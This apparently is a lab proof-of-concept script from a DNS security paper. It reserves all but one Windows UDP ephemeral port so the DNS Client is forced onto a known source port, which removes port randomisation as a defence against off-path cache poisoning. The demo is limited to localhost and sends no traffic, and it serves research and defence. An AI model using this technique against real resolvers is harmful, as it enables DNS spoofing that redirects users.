"""
reserve_ports.py  --  Demonstrates the core trick of the paper:
"collapse the source-port entropy to zero".

An UNPRIVILEGED process can open a UDP socket on (almost) every port in the
OS ephemeral range. If it leaves exactly ONE port free, the Windows DNS Client
service is *forced* to use that one port for its next outgoing query -- so the
off-path attacker no longer has to guess the 16-bit source port. All that is
left to brute-force is the 16-bit TXID.

Safe: it only binds local UDP sockets on 127.0.0.1 and sends no traffic.
Run it, then watch lab_resolver.py (mode=observe) log the forced port.

    python reserve_ports.py                 # auto-detect range, leave start+1 free
    python reserve_ports.py --free-port 50000
    python reserve_ports.py --start 49152 --count 16384 --free-port 49153
"""
import argparse
import socket
import subprocess
import sys


def detect_dynamic_range():
    """Read the Windows UDP dynamic port range; fall back to the documented default."""
    start, count = 49152, 16384
    try:
        out = subprocess.run(
            ["netsh", "int", "ipv4", "show", "dynamicportrange", "udp"],
            capture_output=True, text=True, timeout=10,
        ).stdout
        for line in out.splitlines():
            low = line.lower()
            if "start port" in low:
                start = int(line.split(":")[1].strip())
            elif "number of ports" in low:
                count = int(line.split(":")[1].strip())
    except Exception:
        pass
    return start, count


def main():
    ap = argparse.ArgumentParser(description="Reserve all UDP ephemeral ports but one.")
    ap.add_argument("--host", default="127.0.0.1",
                    help="local address to reserve on (default 127.0.0.1)")
    ap.add_argument("--start", type=int, default=None, help="first ephemeral port")
    ap.add_argument("--count", type=int, default=None, help="number of ports in range")
    ap.add_argument("--free-port", type=int, default=None,
                    help="the one port to leave open (default = start+1)")
    args = ap.parse_args()

    d_start, d_count = detect_dynamic_range()
    start = args.start if args.start is not None else d_start
    count = args.count if args.count is not None else d_count
    end = start + count
    free_port = args.free_port if args.free_port is not None else start + 1

    if not (start <= free_port < end):
        print(f"[!] free-port {free_port} is outside the range {start}-{end-1}")
        sys.exit(1)

    print(f"[*] Ephemeral range : {start}-{end-1}  ({count} ports)")
    print(f"[*] Leaving open    : {free_port}   <-- the DNS client will be forced here")
    print(f"[*] Reserving the other {count-1} ports on {args.host} ...")

    held = []
    could_not_bind = 0
    for port in range(start, end):
        if port == free_port:
            continue
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            s.bind((args.host, port))
            held.append(s)
        except OSError:
            # Already in use by something else -> still unavailable to the DNS
            # client, which is fine for the demo.
            could_not_bind += 1
            s.close()

    print(f"[+] Reserved {len(held)} ports "
          f"({could_not_bind} were already busy and are also unavailable).")
    print(f"[+] Port entropy is now ~0.  Only {free_port} remains for DNS.")
    print()
    print("    Verify the free port really is free:")
    print(f"        python -c \"import socket;s=socket.socket(2,2);"
          f"s.bind(('{args.host}',{free_port}));print('free: yes');s.close()\"")
    print()
    try:
        input("[*] Holding the ports. Press Enter to release and exit... ")
    except KeyboardInterrupt:
        pass
    for s in held:
        s.close()
    print("[*] Released. Done.")


if __name__ == "__main__":
    main()
